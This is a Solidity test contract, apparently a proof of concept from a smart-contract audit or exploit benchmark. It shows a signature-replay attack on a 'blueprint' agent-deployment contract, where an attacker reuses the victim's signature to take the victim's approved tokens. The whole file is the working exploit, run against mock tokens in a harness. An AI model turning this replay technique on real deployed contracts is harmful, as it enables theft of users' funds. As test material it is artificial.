// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_105_L03_r1 is ExhibitHarness {
    address internal victim;
    address internal attacker;
    uint256 internal constant VICTIM_PK = 0xA11CE;
    uint256 internal constant UPDATE_COST = 100e18;

    function exploit() internal override {
        victim = vm.addr(VICTIM_PK);
        attacker = address(0xB0B);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_victim_extra_approval", 1);

        _setupProtocol();
        _setupVictim();

        bytes32 projectId = bytes32(uint256(1));
        string memory config = "config";
        string memory url = "app.crestal.network";
        bytes memory sig = _sign(projectId, config, url);

        vm.prank(victim);
        bytes32 requestID = blueprint.createAgentWithTokenWithSig(
            projectId, config, workerAddress, url, address(mockToken), sig
        );

        uint256 balBefore = mockToken.balanceOf(victim);
        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projectId, requestID, config, sig
        );
        uint256 balAfter = mockToken.balanceOf(victim);

        assertEq(balBefore - balAfter, UPDATE_COST, "victim did not lose tokens via replay");
    }

    function _setupProtocol() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), UPDATE_COST);
    }

    function _setupVictim() private {
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), UPDATE_COST);
    }

    function _sign(bytes32 projectId, string memory config, string memory url)
        private
        view
        returns (bytes memory)
    {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, config, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        return abi.encodePacked(r, s, v);
    }
}
